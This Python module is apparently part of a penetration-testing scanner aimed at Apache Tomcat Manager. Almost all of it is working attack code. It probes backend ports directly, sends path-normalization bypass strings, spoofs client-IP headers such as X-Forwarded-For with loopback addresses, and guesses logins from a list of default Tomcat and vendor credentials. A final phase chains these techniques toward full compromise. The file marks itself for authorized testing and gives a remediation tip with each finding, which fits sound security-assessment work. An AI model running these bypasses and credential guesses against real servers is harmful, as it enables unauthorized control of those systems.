"""
Bypass & Exploitation Scanner (Authorized Pentest Only)
───────────────────────────────────────────────────────
Attempts to bypass Reverse Proxy / RemoteAddrValve restrictions
to reach Tomcat Manager using known techniques.

⚠️  This module should ONLY be used with explicit authorization.
"""

from typing import List, Dict, Optional, Tuple
import requests
import socket
import ssl
import urllib3

from .base import BaseScannerModule, Finding
from config import (
    MANAGER_ENDPOINTS,
    RISK_CRITICAL,
    RISK_HIGH,
    RISK_MEDIUM,
    RISK_LOW,
    RISK_INFO,
    REQUEST_TIMEOUT,
    USER_AGENT,
)

# Suppress SSL warnings
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


class BypassScanner(BaseScannerModule):
    """
    Attempt to bypass access controls on Tomcat Manager
    using known techniques (authorized pentest).
    """

    name = "Proxy Bypass & Manager Access Scanner"
    description = (
        "Attempts to reach Tomcat Manager by bypassing reverse proxy "
        "and RemoteAddrValve restrictions (authorized pentest)."
    )

    # ── Direct backend ports to try ──────────────────────────────────────
    DIRECT_PORTS = [
        (8443, "https"),
        (8080, "http"),
        (443, "https"),
        (80, "http"),
    ]

    # ── URL normalization / path traversal bypasses ──────────────────────
    PATH_BYPASSES = [
        # Tomcat path normalization tricks (CVE-2018-11759 style)
        "/manager/html",
        "/manager%2Fhtml",
        "/manager/..;/html",
        "/manager;/html",
        "/manager/;/html",
        "/manager/.;/html",
        "/;/manager/html",
        "//manager//html",
        "/Manager/html",
        "/MANAGER/html",
        "/manager/html/",
        "/manager/html;.js",
        "/manager/html;.css",
        "/manager/html;.ico",
        "/manager/html;jsessionid=test",
        "/.;/manager/html",
        "/./manager/html",
        "/manager%0a/html",
        "/manager/status",
        "/manager/text",
        "/manager/jmxproxy",
        "/host-manager/html",
    ]

    # ── Header-based bypasses (spoof internal IP) ────────────────────────
    SPOOF_HEADERS_LIST = [
        {"X-Forwarded-For": "127.0.0.1"},
        {"X-Forwarded-For": "127.0.0.1, 10.0.0.1"},
        {"X-Real-IP": "127.0.0.1"},
        {"X-Originating-IP": "127.0.0.1"},
        {"X-Remote-IP": "127.0.0.1"},
        {"X-Client-IP": "127.0.0.1"},
        {"X-Remote-Addr": "127.0.0.1"},
        {"X-Forwarded-Host": "localhost"},
        {"X-Host": "localhost"},
        {"Forwarded": "for=127.0.0.1"},
        {"X-Forwarded-For": "::1"},
        {"X-Real-IP": "::1"},
        # Combine multiple headers
        {
            "X-Forwarded-For": "127.0.0.1",
            "X-Real-IP": "127.0.0.1",
            "X-Originating-IP": "127.0.0.1",
        },
    ]

    # ── Common default credentials ───────────────────────────────────────
    DEFAULT_CREDS = [
        ("tomcat", "tomcat"),
        ("tomcat", "s3cret"),
        ("admin", "admin"),
        ("admin", "password"),
        ("manager", "manager"),
        ("tomcat", "password"),
        ("admin", "tomcat"),
        ("tomcat", "admin"),
        ("role1", "role1"),
        ("root", "root"),
        ("tomcat", "changethis"),
        ("admin", ""),
        ("tomcat", ""),
        ("admin", "j5Brn9"),       # Some known defaults
        ("cxsdk", "kdsxc"),
        ("xampp", "xampp"),
        ("QCC", "QLogic66"),
        ("ovwebusr", "OvsxS3cur1ty"),
    ]

    def run(self) -> List[Finding]:
        print(f"    [~] Phase 1: Direct port access (bypassing reverse proxy)...")
        self._phase_direct_port_access()

        print(f"    [~] Phase 2: URL normalization & path traversal bypasses...")
        self._phase_path_bypasses()

        print(f"    [~] Phase 3: Header spoofing (X-Forwarded-For, X-Real-IP)...")
        self._phase_header_spoofing()

        print(f"    [~] Phase 4: Default credential testing...")
        self._phase_default_credentials()

        print(f"    [~] Phase 5: Combined attacks (direct port + headers + creds)...")
        self._phase_combined_attacks()

        return self.findings

    # ═══════════════════════════════════════════════════════════════════════
    #  Phase 1: Access Manager through direct backend ports
    # ═══════════════════════════════════════════════════════════════════════

    def _phase_direct_port_access(self) -> None:
        """Try accessing manager endpoints through open backend ports."""
        for port, proto in self.DIRECT_PORTS:
            if not self._is_port_open(port):
                continue

            print(f"      [→] Port {port} ({proto}) is open, testing manager access...")
            for path in ["/manager/html", "/manager/status", "/host-manager/html", "/manager/"]:
                url = f"{proto}://{self.target}:{port}{path}"
                resp = self._safe_request("GET", url)
                if resp is None:
                    continue

                status = resp.status_code
                evidence = self._build_evidence(url, "GET", resp)

                if status == 200:
                    self.add_finding(
                        title=f"🚨 MANAGER ACCESSIBLE via direct port {port}: {path}",
                        risk_level=RISK_CRITICAL,
                        description=(
                            f"The Tomcat Manager at {path} is directly accessible "
                            f"through port {port}, completely bypassing the reverse proxy. "
                            f"This is a critical security vulnerability."
                        ),
                        detail=self._format_response_detail(resp, url),
                        recommendation=(
                            f"IMMEDIATELY block port {port} on the external firewall. "
                            f"Bind the connector to 127.0.0.1 in server.xml."
                        ),
                        evidence=evidence,
                    )
                elif status == 401:
                    www_auth = resp.headers.get("WWW-Authenticate", "")
                    self.add_finding(
                        title=f"⚠️ MANAGER REACHABLE (401) via direct port {port}: {path}",
                        risk_level=RISK_HIGH,
                        description=(
                            f"The Manager at {path} is reachable through port {port} "
                            f"and prompts for authentication (HTTP 401). "
                            f"The reverse proxy is bypassed — only credentials protect the manager."
                        ),
                        detail=(
                            f"URL: {url}\n"
                            f"Status: 401\n"
                            f"WWW-Authenticate: {www_auth}\n"
                            f"Server: {resp.headers.get('Server', 'N/A')}"
                        ),
                        recommendation=(
                            f"Block port {port} externally. Even with auth, direct "
                            f"exposure allows brute-force attacks against the manager."
                        ),
                        evidence=evidence,
                    )
                elif status == 403:
                    self.add_finding(
                        title=f"Manager blocked (403) via port {port}: {path}",
                        risk_level=RISK_MEDIUM,
                        description=(
                            f"Port {port} is open and reachable, but {path} returns 403. "
                            f"RemoteAddrValve or security constraints may still be blocking."
                        ),
                        detail=self._format_response_detail(resp, url),
                        recommendation=(
                            f"Good — RemoteAddrValve is blocking even on direct port. "
                            f"However, port {port} should still be firewalled."
                        ),
                        evidence=evidence,
                    )

    # ═══════════════════════════════════════════════════════════════════════
    #  Phase 2: Path normalization / traversal bypasses
    # ═══════════════════════════════════════════════════════════════════════

    def _phase_path_bypasses(self) -> None:
        """Try URL normalization and path traversal tricks."""
        # Try on the main URL first
        base_urls = [self.base_url]
        # Also try on direct open ports
        for port, proto in self.DIRECT_PORTS:
            if self._is_port_open(port):
                base_urls.append(f"{proto}://{self.target}:{port}")

        for base in base_urls:
            for path in self.PATH_BYPASSES:
                url = f"{base}{path}"
                resp = self._safe_request("GET", url)
                if resp is None:
                    continue

                status = resp.status_code
                body_lower = resp.text.lower()

                if status == 200 and self._contains_manager_content(body_lower):
                    self.add_finding(
                        title=f"🚨 PATH BYPASS SUCCESSFUL: {path}",
                        risk_level=RISK_CRITICAL,
                        description=(
                            f"Accessed Tomcat Manager using path normalization bypass: {url}. "
                            f"This circumvents access controls through URL manipulation."
                        ),
                        detail=self._format_response_detail(resp, url),
                        recommendation=(
                            "Update Tomcat to the latest version. Configure security "
                            "constraints at the application level, not just at the proxy."
                        ),
                        evidence=self._build_evidence(url, "GET", resp),
                    )
                elif status == 401:
                    self.add_finding(
                        title=f"Path bypass reached auth prompt: {path}",
                        risk_level=RISK_HIGH,
                        description=(
                            f"URL normalization bypass {path} reached the authentication "
                            f"layer (401) at {base}, bypassing the 403 restriction."
                        ),
                        detail=self._format_response_detail(resp, url),
                        recommendation=(
                            "The path normalization bypassed the proxy/valve restriction. "
                            "Apply URL normalization at the proxy level and update Tomcat."
                        ),
                        evidence=self._build_evidence(url, "GET", resp),
                    )

    # ═══════════════════════════════════════════════════════════════════════
    #  Phase 3: Header spoofing to bypass RemoteAddrValve
    # ═══════════════════════════════════════════════════════════════════════

    def _phase_header_spoofing(self) -> None:
        """Spoof internal IP headers to bypass RemoteAddrValve."""
        target_urls = [f"{self.base_url}/manager/html"]
        # Add direct ports
        for port, proto in self.DIRECT_PORTS:
            if self._is_port_open(port):
                target_urls.append(f"{proto}://{self.target}:{port}/manager/html")

        for url in target_urls:
            for spoof_headers in self.SPOOF_HEADERS_LIST:
                headers = {"User-Agent": USER_AGENT}
                headers.update(spoof_headers)

                resp = self._safe_request("GET", url, extra_headers=spoof_headers)
                if resp is None:
                    continue

                status = resp.status_code
                header_names = ", ".join(f"{k}: {v}" for k, v in spoof_headers.items())

                if status == 200 and self._contains_manager_content(resp.text.lower()):
                    self.add_finding(
                        title=f"🚨 HEADER SPOOFING BYPASS SUCCESSFUL",
                        risk_level=RISK_CRITICAL,
                        description=(
                            f"Bypassed RemoteAddrValve using header spoofing: {header_names}. "
                            f"The Tomcat Manager is now fully accessible."
                        ),
                        detail=(
                            f"URL: {url}\n"
                            f"Spoofed Headers: {header_names}\n"
                            f"Status: {status}\n"
                            f"Response size: {len(resp.content)} bytes"
                        ),
                        recommendation=(
                            "Configure RemoteAddrValve to use remoteIpHeader only from "
                            "trusted proxies. Set 'internalProxies' correctly in "
                            "RemoteIpValve configuration."
                        ),
                        evidence=self._build_evidence(url, "GET", resp,
                                                       extra={"spoofed_headers": spoof_headers}),
                    )
                    return  # Found a working bypass, no need to keep testing
                elif status == 401:
                    self.add_finding(
                        title=f"⚠️ Header spoof reached auth (401): {header_names}",
                        risk_level=RISK_HIGH,
                        description=(
                            f"Header spoofing with {header_names} bypassed the 403 "
                            f"and reached the authentication layer at {url}."
                        ),
                        detail=self._format_response_detail(resp, url),
                        recommendation=(
                            "RemoteAddrValve trusts spoofed headers. Reconfigure "
                            "to only accept X-Forwarded-For from the known proxy IP."
                        ),
                        evidence=self._build_evidence(url, "GET", resp,
                                                       extra={"spoofed_headers": spoof_headers}),
                    )
                    return  # Found a working technique

    # ═══════════════════════════════════════════════════════════════════════
    #  Phase 4: Test default credentials
    # ═══════════════════════════════════════════════════════════════════════

    def _phase_default_credentials(self) -> None:
        """Test common default credentials against manager endpoints."""
        # Find endpoints that return 401 (authentication required)
        target_urls = []

        # Try main URL
        for path in ["/manager/html", "/manager/status", "/host-manager/html"]:
            url = f"{self.base_url}{path}"
            resp = self._safe_request("GET", url)
            if resp and resp.status_code == 401:
                target_urls.append(url)

        # Try direct ports
        for port, proto in self.DIRECT_PORTS:
            if self._is_port_open(port):
                for path in ["/manager/html", "/manager/status"]:
                    url = f"{proto}://{self.target}:{port}{path}"
                    resp = self._safe_request("GET", url)
                    if resp and resp.status_code == 401:
                        target_urls.append(url)

        if not target_urls:
            self.add_finding(
                title="No 401 endpoints found for credential testing",
                risk_level=RISK_INFO,
                description=(
                    "No manager endpoints returned HTTP 401. "
                    "Credential testing skipped (no auth prompt found)."
                ),
                recommendation="N/A",
            )
            return

        # Test credentials against each 401 endpoint
        for url in target_urls:
            print(f"      [→] Testing {len(self.DEFAULT_CREDS)} default credentials against {url}...")
            for username, password in self.DEFAULT_CREDS:
                resp = self._safe_request("GET", url, auth=(username, password))
                if resp is None:
                    continue

                if resp.status_code == 200:
                    self.add_finding(
                        title=f"🚨🚨 DEFAULT CREDENTIALS WORK: {username}:{password}",
                        risk_level=RISK_CRITICAL,
                        description=(
                            f"Successfully authenticated to {url} using default "
                            f"credentials: username='{username}', password='{password}'. "
                            f"This grants full control over the Tomcat server."
                        ),
                        detail=(
                            f"URL: {url}\n"
                            f"Username: {username}\n"
                            f"Password: {password}\n"
                            f"Status: 200 OK\n"
                            f"Response size: {len(resp.content)} bytes\n"
                            f"Server: {resp.headers.get('Server', 'N/A')}"
                        ),
                        recommendation=(
                            "IMMEDIATELY change all default credentials in "
                            "conf/tomcat-users.xml. Use strong, unique passwords. "
                            "Consider disabling the Manager application entirely."
                        ),
                        evidence=self._build_evidence(url, "GET", resp,
                                                       extra={"username": username,
                                                              "password": password}),
                    )
                    return  # Critical finding, stop testing
                elif resp.status_code == 403:
                    # Creds might be valid but role is wrong
                    self.add_finding(
                        title=f"Credentials accepted but role denied: {username}",
                        risk_level=RISK_HIGH,
                        description=(
                            f"Credentials {username}:{password} were accepted (no 401) "
                            f"but returned 403 — user may lack the manager-gui role."
                        ),
                        detail=f"URL: {url}\nCredentials: {username}:{'*' * len(password)}",
                        recommendation=(
                            "These credentials are valid! Change them immediately "
                            "even if the role doesn't grant manager access."
                        ),
                        evidence=self._build_evidence(url, "GET", resp,
                                                       extra={"username": username}),
                    )

    # ═══════════════════════════════════════════════════════════════════════
    #  Phase 5: Combined attacks
    # ═══════════════════════════════════════════════════════════════════════

    def _phase_combined_attacks(self) -> None:
        """Combine direct port + header spoofing + path tricks + creds."""
        # Try the most promising combinations
        best_combos = []

        for port, proto in self.DIRECT_PORTS:
            if not self._is_port_open(port):
                continue
            for path in ["/manager/html", "/manager/..;/html", "/;/manager/html",
                         "/manager;/html"]:
                for spoof in [
                    {"X-Forwarded-For": "127.0.0.1"},
                    {"X-Real-IP": "127.0.0.1"},
                ]:
                    url = f"{proto}://{self.target}:{port}{path}"
                    resp = self._safe_request("GET", url, extra_headers=spoof)
                    if resp is None:
                        continue

                    if resp.status_code == 401:
                        # Auth prompt reached! Try creds
                        for user, pwd in self.DEFAULT_CREDS[:5]:  # Top 5 creds
                            resp2 = self._safe_request("GET", url, auth=(user, pwd),
                                                        extra_headers=spoof)
                            if resp2 and resp2.status_code == 200:
                                self.add_finding(
                                    title=f"🚨🚨🚨 FULL COMPROMISE: port {port} + bypass + creds",
                                    risk_level=RISK_CRITICAL,
                                    description=(
                                        f"Achieved full Manager access through combined attack:\n"
                                        f"1. Direct port: {port}\n"
                                        f"2. Path bypass: {path}\n"
                                        f"3. Header spoof: {list(spoof.keys())[0]}\n"
                                        f"4. Credentials: {user}:{pwd}"
                                    ),
                                    detail=(
                                        f"URL: {url}\n"
                                        f"Port: {port}\n"
                                        f"Path: {path}\n"
                                        f"Headers: {spoof}\n"
                                        f"Credentials: {user}:{pwd}\n"
                                        f"Status: 200\n"
                                        f"Server: {resp2.headers.get('Server', 'N/A')}"
                                    ),
                                    recommendation=(
                                        "CRITICAL: Multiple security layers failed. "
                                        "1) Firewall the direct port. "
                                        "2) Update Tomcat to patch path normalization. "
                                        "3) Fix RemoteAddrValve config. "
                                        "4) Change all default credentials."
                                    ),
                                    evidence=self._build_evidence(url, "GET", resp2,
                                                                   extra={"port": port,
                                                                          "path_bypass": path,
                                                                          "spoof_headers": spoof,
                                                                          "username": user}),
                                )
                                return
                    elif resp.status_code == 200:
                        body = resp.text.lower()
                        if self._contains_manager_content(body):
                            self.add_finding(
                                title=f"🚨 COMBINED BYPASS: port {port} + path + headers",
                                risk_level=RISK_CRITICAL,
                                description=(
                                    f"Manager accessible via combined bypass at {url} "
                                    f"with headers {spoof}."
                                ),
                                detail=self._format_response_detail(resp, url),
                                recommendation="Apply all recommended fixes immediately.",
                                evidence=self._build_evidence(url, "GET", resp),
                            )
                            return

    # ═══════════════════════════════════════════════════════════════════════
    #  Utility methods
    # ═══════════════════════════════════════════════════════════════════════

    def _safe_request(
        self,
        method: str,
        url: str,
        auth: Optional[Tuple[str, str]] = None,
        extra_headers: Optional[Dict] = None,
    ) -> Optional[requests.Response]:
        """Make an HTTP request, returning None on any error."""
        headers = {"User-Agent": USER_AGENT}
        if extra_headers:
            headers.update(extra_headers)
        try:
            return requests.request(
                method, url,
                headers=headers,
                auth=auth,
                timeout=REQUEST_TIMEOUT,
                allow_redirects=False,
                verify=False,
            )
        except requests.exceptions.RequestException:
            return None

    def _is_port_open(self, port: int) -> bool:
        """Quick TCP check if a port is open."""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            result = sock.connect_ex((self.target, port))
            sock.close()
            return result == 0
        except Exception:
            return False

    def _contains_manager_content(self, body_lower: str) -> bool:
        """Check if the response body contains Tomcat Manager content."""
        markers = [
            "tomcat web application manager",
            "manager application",
            "list applications",
            "/manager/html/undeploy",
            "/manager/html/deploy",
            "server status",
            "jvm memory",
            "tomcat manager app",
        ]
        return any(m in body_lower for m in markers)

    def _format_response_detail(self, resp: requests.Response, url: str) -> str:
        """Format response details as readable text."""
        lines = [
            f"URL: {url}",
            f"Status: {resp.status_code}",
            f"Server: {resp.headers.get('Server', 'N/A')}",
            f"Content-Type: {resp.headers.get('Content-Type', 'N/A')}",
            f"Response size: {len(resp.content)} bytes",
        ]
        www_auth = resp.headers.get("WWW-Authenticate")
        if www_auth:
            lines.append(f"WWW-Authenticate: {www_auth}")
        return "\n".join(lines)

    def _build_evidence(
        self,
        url: str,
        method: str,
        resp: requests.Response,
        extra: Optional[Dict] = None,
    ) -> Dict:
        """Build evidence dictionary."""
        ev = {
            "url": url,
            "method": method,
            "status_code": resp.status_code,
            "server": resp.headers.get("Server", "N/A"),
            "content_length": len(resp.content),
            "headers": dict(resp.headers),
        }
        if extra:
            ev.update(extra)
        return ev
